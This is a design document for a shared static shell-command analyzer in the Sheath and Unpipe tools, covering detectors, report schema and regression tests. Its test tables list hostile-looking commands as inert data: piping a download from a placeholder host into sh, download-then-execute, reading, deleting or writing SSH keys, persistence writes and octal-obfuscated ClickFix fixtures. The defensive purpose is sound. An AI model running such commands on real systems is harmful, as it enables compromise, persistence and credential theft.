# Unified command analysis for Sheath and Unpipe

**Goal** — Define a command's effects and security findings once. Given equivalent input facts, the REPL, `sheath analyze` and Unpipe should agree on what can change and why it matters. Only the REPL can authorize and execute a reviewed command.

**Scope** — Phases 1–5 established shared classification. Phases 6–9 cover remaining differences in evaluation, evidence and regression testing. The coverage below applies to modeled command forms. See [the shell guide](SHELL.md) for supported commands and policy configuration.

See the [shared analysis backlog](ANALYSIS_BACKLOG.md) for open refactors, reproduced gaps and acceptance tests.

## Final architecture

```text
                         Input text
                        /          \
             Source inspection   Brush AST
                                 /        \
                      Concrete facts    Symbolic facts
                                 \        /
                        Shared value model
                                |
                    Call + rules + input facts
                                |
                  Command and operand decoders
                                |
                Operations, effects, children,
                  uncertainty and provenance
                                |
              Security detectors + source findings
                                |
                       Analysis report
                 /             |             \
          REPL preview    sheath analyze     Unpipe
          and approval     text or JSON     plan, inventory,
                |                           script history
        Execution adapter
```

The concrete and symbolic evaluators have different responsibilities even in the final design. Both supply facts to the same classifier and detectors. The analysis report contains no executable command buffer. Execution uses the frozen, reviewed syntax tree held by the REPL.

| Boundary | Owner and responsibility |
|---|---|
| Input | The caller reads a line, file, clipboard or stdin, or fetches an explicitly requested HTTPS source. Source inspection can flag characters that parsing would discard, including comments. |
| Concrete evaluation | [Sheath's planner](../src/plan.rs) validates expansions, resolves executables and redirects, and records the exact arguments for review. It can observe the host filesystem. |
| Symbolic evaluation | [The shared walker](../src/analysis/review/flow.rs) follows functions, branches, assignments, substitutions and pipes. It represents runtime values and their origins without invoking the programs. |
| Shared inference | [The classifier](../src/analysis/mod.rs) uses immutable rules and argument facts. Detectors consume source, effects and data flow. Neither layer launches processes, reads user files or asks for permission. |
| Consumers | [Policy](../src/policy.rs) decides approval and routing. [The preview](../src/preview.rs) and [review builder](../src/analysis/review.rs) present the facts in forms appropriate to their users. |

### Shared command descriptions and byte streams

Both review commands render the same ordered actions. Sheath adds its concrete permission list when available. A scratch directory therefore appears as `create scratch directory` alongside `create_dir`. The POSIX decoder distinguishes files, directories and dry runs. Only the walker assigns symbolic scratch names. A dry run adds no creation effect.

[Shared intents](../src/analysis/intent.rs) supply capability descriptions for direct and wrapped commands. The filter decoder identifies in-place editing and programs requiring review. [Filter evaluation](../src/analysis/value/filter.rs) can fold supported literal input while the walker tracks file and pipe origins.

[Printf evaluation](../src/analysis/value/printf.rs) preserves up to 4 KiB of literal output, including NUL and non-UTF-8 bytes, for bounded downstream decoders. Binary input reaching a shell gets a byte count in the review. Variable assignments, command substitutions and unresolved arguments cannot establish an exact binary stream. Recovered content stays out of JSON and is never executed.

### Where a new command rule belongs

| Decision | Shared owner | What the caller still decides |
|---|---|---|
| Command behavior | [Utility decoders](../src/analysis/utilities.rs) and [intents](../src/analysis/intent.rs) select operands, capability severity and action descriptions, including wrapper children. | The walker applies these facts to variables, conditions, and file origins. |
| Byte streams | [Stream types](../src/analysis/stream.rs) identify the transform and the subset eligible for recovery. | The walker supplies known input bytes. Display labels never select a decoder. |
| Paths and redirects | [Redirect modes](../src/analysis/redirect.rs) map Brush syntax to effects. File targets share suffix construction and lexical normalization. | The planner restricts executable redirects and checks physical path aliases. Symbolic review can describe additional syntax. |
| Shell input | [Pipe facts](../src/analysis/detectors/mod.rs) follow decoded wrapper children, including lock commands. | The REPL also blocks ambiguous shell arguments as a precaution. For example, review recognizes that the final word in `env echo sh` is data, while the execution guard still blocks piping to that stage. |
| Automatic source review | [Request decoding](../src/analysis/download.rs) identifies an eligible HTTPS URL by argument index on a direct curl invocation. Children never pass their index to a wrapper. | Only the REPL intercept can use that index to request a review. It checks the pipeline shape, redirects and sensitive expansions first. Both analysis commands treat the reviewed pipeline as data. |

When adding a rule, test the direct and wrapped forms in [differential tests](../tests/differential.rs). Include a negative case whenever a new decoder can affect execution or fetching.

## Starting point and remaining gaps

The existing classifier already handles common POSIX tools, filters, transfers, wrappers, package scopes and compression. The adapters also recognize changes in system and user binary directories. The original divergence was most visible when a tool's effects were correctly inferred but only one caller warned about the destination or the source of its input.

For simple foreground pipelines, `sheath analyze` uses concrete inspection and can infer an unavailable tool by name. Missing executables still fail during actual REPL execution. Compound syntax and unsupported expansions fall back to symbolic review. Program availability, the current directory, symlink resolution and local policy can change the observations available to each mode. Compare results under the same assumptions and make differences explicit.

## Phase 1 — Type the analysis result

Keep the borrowed, per-command `Analysis` and its existing `op`, `role`, `children` and `uncertainty` fields. Replace capability-target tuples with `Effect` records. Attach command-level findings to the analysis. Use a shared `Findings` collection to aggregate evidence across commands, redirects and the original source so a finding can describe more than one stage.

| Record | Meaning |
|---|---|
| `Effect { cap, target, certainty }` | One inferred permission. Targets distinguish stdin, paths, generated filenames, default operands, process IDs and an absent target. |
| `Certainty` | `Inferred` follows from the modeled invocation. `Possible` records a conditional alternative, such as either binary destination for a global npm installation. Neither establishes that an operation actually happened. |
| `Op` and `Child` | The operation describes what a tool does to values or state. Each decoded child preserves its own arguments and analysis. |
| `Reason` | Unknown tools, unsupported options, ambiguous operands, runtime data and platform differences remain visible even when some effects are known. |
| `Finding { kind, severity, evidence }` | A security conclusion with a typed `FindingKind`, an ordered `Severity` from low through critical and a reason a reviewer can inspect. Evidence must survive terminal escaping and redaction. |

For example, `cp file ~/.ssh/authorized_keys` reads a file and writes a destination. The independent high-severity finding explains the change to SSH authorization. The same write to an ordinary project file has different security implications. Preserve the write even if the destination cannot be fully resolved.

**Exit criteria** — Both consumers use typed effects. A configuration-dependent install retains each possible destination. Redirects and child effects survive aggregation exactly once. Unsupported options preserve known effects and uncertainty. Existing policy precedence and execution tests pass.

## Phase 2 — Share security detectors

Place pure detectors under [`src/analysis/detectors/`](../src/analysis/detectors/). Run them as soon as the relevant evidence exists, with inputs from either evaluator. Classify binary-directory changes as `BinaryChange` and package operations that change installed software as `PackageChange`. These findings explain the impact of the underlying capabilities, including configuration-dependent alternatives.

| Detection | Evidence and expected behavior |
|---|---|
| `SensitivePath` | Match path components and access intent for SSH keys, credentials and configuration. A path printed in a message is insufficient evidence of file access. |
| `Persistence` | Distinguish modifying shell startup files, service definitions, cron entries and launch agents from reading them. Recognize registration commands where the arguments identify the action. |
| `HiddenCharacter` | Inspect original text for bidirectional controls, invisible characters and terminal controls. Preserve line and column information. Ordinary non-ASCII prose has a lower severity. |
| `ObfuscatedCommand` | Check how a command name or code argument was built. Track numeric escapes, decoder output, assignment depth and fragment joins. Keep ordinary ANSI logging and shallow package aliases quiet. Group reconstructed stages by pipeline. |
| `WrittenExecution` and `RuntimeExecution` | Critical when a prior write reaches execution or runtime input determines code. Follow recognized wrapper children, script operands, redirected stdin and command substitutions in execution positions. |
| `ShellPipe` and `DownloadExecution` | Flag input piped into a shell, including supported wrappers. Preserve an available producer or download origin. A pipeline can be critical even when its bytes remain unknown. |

A detector may see fewer facts in one mode. Phase 4 tracks modeled assignments, file operations and uncertain branches within fixed budgets. Preserve the existing symbolic fallback and Unpipe's bounded payload previews during migration. The UI may repeat critical alerts above and below a report without duplicating the underlying finding.

**Exit criteria** — Run the parity cases below through both entry points. Verify negative cases for literal messages, lookalike path prefixes, terminal colors and short aliases. Hidden characters in comments remain visible. Severity cannot fall when a critical finding follows an earlier warning. No detector can initiate a download, sandbox launch or approval.

Keep the [ClickFix detection and reconstruction cases](CLICKFIX.md) in the migration suite. Phase 2 shares the decision to warn. Phases 3–5 must preserve the underlying operations, reconstructed text and presentation safeguards.

## Phase 3 — Finish sharing command decoders

Use [the embedded policy](../policies/default.toml) to select `Syntax` decoders. Migrate one family at a time, retaining each existing adapter until typed facts cover its behavior.

| Family | Decoder contract |
|---|---|
| Archives | Complete `tar`, `zstd` and `xz` support. Preserve stream output, input removal and extraction destinations without opening archives. |
| Verification tools | Model `openssl` and `gpg` subcommands, inputs and outputs. Distinguish an attempt to verify a file from a verified result. |
| Files and metadata | Complete `install`, `ln`, `chmod`, `chown`, `chgrp` and `xattr` operand handling. Represent executable bits, link targets and changes to extended attributes explicitly. |
| Shell execution | Identify code positions and child commands in `eval`, `source`, `exec` and interpreter options. Keep unknown code symbolic. |
| System configuration | Decode `systemctl`, `launchctl` and `crontab` operations. Supply the persistence detector with typed intent and targets. |

[Decoder tests](../src/analysis/tests.rs) and [paired reports](../tests/decoders.rs) exercise the five families. Literal shell children are decoded only for simple supported words. Compound inline programs remain uncertain. Archive members stay opaque.

**Exit criteria** — Each family has table-driven decoder tests and paired consumer tests covering ordinary, destructive and unknown forms. Remove duplicate flag parsing from the walker once these pass. Preserve mandatory approval rules.

## Phase 4 — Share value and provenance semantics

[The value model](../src/analysis/value.rs) separates a known literal, a symbolic reference, a derived value and unknown data. A derived value points to bounded provenance records for its inputs and transformation. Keep provenance separate from the text used for display. A symbolic placeholder such as `⟦version⟧` must never become evidence for a safe flag or executable.

1. Represent assignment, concatenation, formatting and filter operations as transformations with input references.
2. Propagate known origins through pipes, redirects and file transfers. Invalidate a file's recorded origin on overwrite or removal.
3. Merge branches conservatively. Retain possible origins and uncertainty when different paths disagree.
4. Bound recursion, operation count, output bytes and provenance size. Emit an incomplete-analysis warning when a limit prevents further inference.
5. Keep script traversal in Unpipe and execution-safe concrete expansion in Sheath. Share the value operations used by both.

The [provenance tests](../tests/provenance.rs) walk backward from consumers through the graph. Values are limited to 4 KiB, with 8,192 records per review and 32 inputs per record. The walker limits command traversal to 10,000 commands, 256 argument values per command and a nesting depth of 12. Limit hits set an incomplete flag. The graph stores transitions, never binary payloads. For simple pipelines, Sheath retains concrete effects and attaches evidence from the source walk. Only the original validated concrete stages reach policy enforcement.

**Exit criteria** — Equivalent literal and symbolic inputs agree whenever values are known. Runtime downloads remain unresolved. A harmless printed value and that same value used as code produce distinct findings. No test requires running the reviewed text.

## Phase 5 — Separate reporting, presentation and enforcement

Build one owned report containing ordered operations, their effects and children, findings with evidence references, uncertainty and aggregate severity. Preserve branch conditions and source locations. Derive inventory from the effects and summary severity from the highest relevant finding or operation. Retain an explicit incomplete status when analysis stops early.

- The REPL renders permissions and findings before applying the existing sandbox and approval rules.
- `sheath analyze` returns a review without invoking the execution path.
- Unpipe renders the script plan, conditional actions, inventory and provenance. Input caching and diffs remain outside inference.
- Both review commands support versioned JSON. Try `sheath analyze --json -- 'npm install -g example'` or `unpipe --json --clipboard`.

**Exit criteria** — Golden tests compare structured reports independently of colors, spacing and headings. A schema version protects downstream consumers. Rendering a report cannot affect policy or reach a launcher.

### Version 1 report

[Report](../src/analysis/report.rs) owns the public facts. The [golden fixture](../tests/fixtures/review-v1.json) is compared against both modes by [CLI tests](../tests/report_cli.rs). The terminal renderer also uses private, bounded notes for grouped evidence, warnings and payload excerpts.

| Field | Meaning |
|---|---|
| `schema_version`, `mode` | Integer `1` and either `concrete` or `symbolic`. Sheath falls back to symbolic review for compound syntax. |
| `operations` | Commands in analysis order, including nested `children`, severity, executable intent, known host, effects and uncertainty. A conditional operation may be skipped. Locations are one-based when available, relative to the parsed fragment. Wrapper children inherit the invocation location. |
| `identity` | Concrete top-level commands include the invoked spelling, resolved path when available, lookup origin and confidence (`resolved`, `name_only` or `untrusted`). Redacted and symbolic operations omit this object. Resolution records the lookup result and cannot certify a binary’s behavior. |
| `evidence` | A list of fixed risk explanations with kind, severity and reason. Terminal excerpts and reconstructed payloads stay private to the presenter. |
| `effects` | Capability, target kind, optional target, certainty and redirect flag. A possible effect and a conditional operation describe separate uncertainties. |
| `findings` | Deduplicated security observations with kind, severity and bounded evidence. Per-operation finding kinds link to those categories. Source-wide findings may have no command. |
| `flow_findings` | Optional per operation and deduplicated at report level. Each finding records confidentiality tags and allowed tags, integrity evidence and required evidence, a path-free source and sink witness, severity, certainty, conditionality and location. A conflict has decision `deny`. Incomplete flows have decision `unknown` and set report `incomplete`. Enforcement is `review_only`. |
| `provenance` | Operations reference IDs in `provenance.records`. Inputs point backward to earlier records. Each record describes a value kind and transformation. The `possible` flag preserves branch uncertainty. The `unresolved` flag marks unavailable output even when a transformation is known. |
| `inventory` | Unique paths and request counts by known host. `executables` records executable-mode changes. `executes` lists explicit execution paths and script files. Its subset `write_then_execute` records an earlier write at the time of use. Directory navigation and unresolved find matches are excluded from file counts. |
| `severity`, `incomplete` | Highest observed severity and an explicit indication of unresolved operations, warnings or exceeded budgets. Opaque output can still have a known operation. A complete report never certifies safety. |

## Phase 6 — Reconcile operations and executable identity

Match a concrete pipeline stage to the symbolic command at its source location. A count or position alone cannot identify the right command. Retain distinct effects, children, findings and value origins. Prefer validated concrete operands for expansions. Suppress stale symbolic aliases and keep unmatched evidence with an explicit indication of uncertainty. Never add inferred permissions to the execution plan.

1. Preserve the invoked name, lookup result, trust category and classification confidence in concrete JSON. A relative executable called `./cat` has no established relationship to the system utility. Missing bare tools still permit a name-based estimate.
2. Share permission inference for `ldd`, `lsof`, locks and common shell utilities. Leave branch evaluation, traps and variable state in the walker. Keep unknown forms conservative.
3. Normalize null-device redirects and wrapper children across consumers. Preserve the redirect in the approval path. Give temporary creations a symbolic identity without claiming an actual filename.

[Reconciliation](../src/analysis/report/reconcile.rs) uses the command word’s line and column in simple pipelines. If a location cannot be matched uniquely, the report retains the extra operation and marks tracking incomplete. [Utility decoders](../src/analysis/utilities.rs) provide the shared facts. Redirects to `/dev/null` have target kind `device` and stay out of file counts.

**Exit criteria** — Compare direct, wrapped, redirected and local-lookalike invocations. A custom policy may change permissions but must preserve security evidence. No duplicate wrapper effect, unresolved path replacement or misattributed provenance should survive reconciliation.

## Phase 7 — Share evidence and risk explanations

Move security evidence into the owned report. Keep raw excerpts private to escaped text presentation. JSON should explain risk through safe categories and reasons without exposing source, payloads, credentials or sensitive environment values. Surface incomplete analysis and reasons when a review stops early.

Both text previews should show the highest risk, standalone numeric reconstructions, shell payload evidence and critical alerts above and below the review. Preserve Sheath's permission list and Unpipe's script narrative. Keep the command-line syntax error contract explicit. Sheath rejects malformed command strings with status 2, while Unpipe can deliver a partial script review.

The [shared renderer](../src/preview/review.rs) uses [report evidence](../src/analysis/report/evidence.rs) for both modes. [Evidence tests](../tests/evidence.rs) check the display and JSON boundaries.

**Exit criteria** — Test standalone escaped text, a harmless shell pipeline, hidden characters and truncation. A reviewer can identify why a report has its severity even when no individual file operation accounts for it. Colors and layout never affect JSON.

[Execution checks](../src/analysis/review/flow/execution.rs) use the simulated file table and value provenance. The walker can inspect verbatim quoted shell source in a nested scope with shared traversal limits. It never parses recovered file bytes or expanded runtime values as a new script. The [regression tests](../tests/provenance.rs) compare the same inputs in both modes and trace the consumer back to the write.

## Phase 8 — Recover bounded data and trace sensitive transfers

Follow the [ClickFix contract](CLICKFIX.md). Recover deterministic data from supported literal Base64, reverse-hex and compressed streams entirely in process. Bound input, cumulative output, expansion and nesting. Invalid, unavailable or oversized data stays unresolved, preserving the ordered chain and downstream findings. Never execute reconstructed data or retrieve a referenced resource.

Connect known file reads and piped data to modeled curl and wget upload operands. Report possible transfer of sensitive inputs with a sanitized host. Keep credentials, headers and bodies out of evidence. A network request alone cannot establish a transfer of private data.

[Recovery](../src/analysis/value/recovery.rs) supports literal standard Base64, plain reverse hex, a single gzip member and a single zstd frame. It enforces the [ClickFix budgets](CLICKFIX.md#preserve-the-transformation-chain). The [transfer detector](../src/analysis/detectors/transfer.rs) tracks explicit file operands, stdin and modeled request body arguments. A `sensitive_upload` finding is a possible disclosure, never proof of delivery.

**Exit criteria** — Use inert fixture bytes, synthetic private paths and reserved hosts. Check layered transforms, invalid and truncated streams, budget exhaustion, and positive and negative upload cases. Retain critical shell warnings when recovery fails.

## Phase 9 — Differential regression gate

Run both CLI binaries from isolated temporary directories with identical source as data. Compare structured operations recursively, including capability targets, certainty, redirects, findings, risk, uncertainty, inventory and provenance. Normalize only documented representations such as home and working-directory prefixes. Test stable text evidence separately.

Keep explicit cases for expected differences in real glob expansion, environment lookup, executable resolution, policy overlays, sensitive-value redaction and input errors. Include compound syntax that selects the same symbolic evaluator. Never feed fixture text to a shell or a network client.

Run `cargo test --offline --locked --test differential` to exercise the [paired CLI gate](../tests/differential.rs). The suite compares effect and finding multisets so order can differ but duplicates still fail. It preserves command order and value graph IDs. The [transfer](../tests/transfers.rs) and [recovery](../tests/recovery.rs) suites exercise additional security cases.

**Exit criteria** — The differential tests run with the normal Cargo suite. Unexpected differences fail with the input and differing facts. Check the JSON fixture, execution sentinels, formatting and Clippy before release.

## Security invariants

1. Review cannot dispatch a producer, command, substitution or redirect. Explicit input acquisition and the tightly constrained intercepted HTTPS review stay outside the analysis core.
2. Only concrete, validated arguments can enter the REPL execution path. Never re-expand an argument after approval. Unknown tools or options cannot silently become trusted reads.
3. Keep classification, routing and mandatory prompts independent. A local sandbox or approval override must not suppress a security finding. Unpipe uses embedded rules even when a user profile overrides REPL classification.
4. Inspect untrusted source before adding terminal colors. Escape control characters, redact sensitive values and bound evidence. Never assume a displayed checksum proves authenticity.
5. Keep static analysis conservative. Completion means a review was produced. A low rating cannot establish safety.

## Regression cases to preserve

The cases below span the shared architecture. Use them as acceptance criteria when replacing an evaluator, decoder or renderer. **Preserve** means both modes already meet the stated expectation. **Intentional** records a difference that should remain.

Pass each input as one argument after `sheath analyze --` and as script text on stdin to `unpipe --inventory -`. Use a process API with an argument vector and a temporary HOME and working directory. Never pass the fixture through an evaluating shell. For the REPL, exercise `analyze --` with correctly quoted input. Check that no script command runs, contacts a server or changes the test directory.

### P0 · Distinguish paths used as data from filesystem effects

| ID | Input text | Preserve in both modes |
|---|---|---|
| PATH-01 | `cp demo.service ~/.config/systemd/user/demo.service` | Read the source, write the destination and report high-severity systemd persistence. A generic write alone misses the risk. |
| PATH-02 | `cat ~/.gitconfig` | One read, a high-severity sensitive-path finding and no write. Keep the concrete protected marker and the symbolic read inventory even if the action list omits passive reads. |
| PATH-03 | `echo 'Remember to back up ~/.ssh'` | Display text only. No file effect, sensitive-path finding or persistence warning. |
| PATH-04 | `echo ~/.ssh/id_ed25519_example` | Expanding a path for display does not read the key. |
| PATH-05 | `cat ~/.ssh/id_ed25519_example` | Sensitive read of that key. No deletion or persistence. |
| PATH-06 | `rm ~/.ssh/id_ed25519_example` | Sensitive, destructive deletion. Do not conflate it with a read or truncation. |

Keep PATH-04 through PATH-06 together. The identical target makes a detector that just scans strings fail the test.

### P0 · Preserve ClickFix evidence

These are inert parser fixtures. The octal sequences represent harmless text. See [ClickFix regression cases](CLICKFIX.md#regression-cases) for layered inputs, uncertain values and negative controls.

| ID | Input text | Current guarantee and remaining work |
|---|---|---|
| CF-01 | `printf '\145\143\150\157 hello' \| sh` | **Preserve** critical shell input and the escaped `echo hello` preview in both modes. A warning alone is insufficient for parity. |
| CF-02 | `$(printf '\145\143\150\157 hello')` | **Preserve** critical obfuscated execution and the reconstruction `echo hello` without a pipe. Honor terminal color settings in the symbolic fallback and retain headings and evidence in plain text. |
| CF-03 | `gceof=$(printf '\155\144\065') _a=$(echo \| ${gceof}) \| echo $_a` | **Preserve** the recovered command name `md5` inside the second substitution. Keep the unknown input symbolic. Never calculate a digest or invent a value for `_a`. |

### P1–P2 · Files, executable intent and evaluation boundaries

| ID | Input text | Current guarantee and remaining work |
|---|---|---|
| FS-01 · P1 | `chmod +x ./demo` | **Preserve** a single `modify_meta` effect and executable inventory entry for `$PWD/demo`. Both must identify the execute-bit change without claiming a content write or execution. |
| FLOW-01 · P1 | `curl -o tool https://example.invalid/tool && ./tool` | **Preserve** the high-severity download finding alongside critical write-then-execute evidence. **Phase 4** must retain the origin through modeled transfers and invalidate it after replacement. See CF-07 through CF-10. |
| FS-02 · P2 | `tar -xzf demo.tar.gz -C ./out` | **Preserve** extraction intent, one archive read and one destination write. Never open the archive or guess its members. |
| GLOB-01 | `cat *.toml` | **Intentional.** With only `Cargo.toml` matching in the test directory, Sheath reports that concrete file. Unpipe retains `$PWD/*.toml` and never enumerates the reviewer's files. |

### Migration gate

1. Keep the IDs with their tests in [the paired suite](../tests/analyze.rs). Before retiring a handler, check the existing behavior in the stronger mode and add the missing assertion for the other mode. Never assert that a known gap must remain.
2. Run both positive and negative controls. Compare typed effects and findings where available. Keep output checks for evidence users must see, including decoded previews and critical alerts.
3. Require the affected cases to pass before removing the old path. A missing operation, weaker finding, raw terminal control or newly executed fixture blocks the migration. Record deliberate differences alongside GLOB-01.

## Verification matrix

Treat the following strings as input data. Use isolated test directories and compare capability, target, certainty and finding kind after normalizing home and working-directory placeholders. A presenter may omit a passive read from its action list.

| Input text | Shared expectation |
|---|---|
| `cp file ~/.ssh/authorized_keys` | Read source, write destination and flag the SSH authorization change. |
| `echo hello >> ~/.bashrc` | Preserve append intent and identify startup-file modification. |
| `curl https://example.invalid/install.sh \| sh` | Identify network intent and critical shell input without fetching the URL. |
| `sudo apt install example` | Keep the nested package operation, elevated invocation and system binary capability. |
| `chmod +x ~/.local/bin/tool` | Identify the user binary change. Preserve executable-mode detail where available. |

Run the [paired review tests](../tests/analyze.rs), [REPL tests](../tests/repl.rs) and [Unpipe tests](../tests/unpipe.rs) together. Include side-effect sentinels for substitutions, redirects and wrappers. Run the full suite before removing a legacy handler.

```sh
cargo fmt --check
cargo test --locked --offline
cargo clippy --locked --offline --all-targets -- -D warnings
```
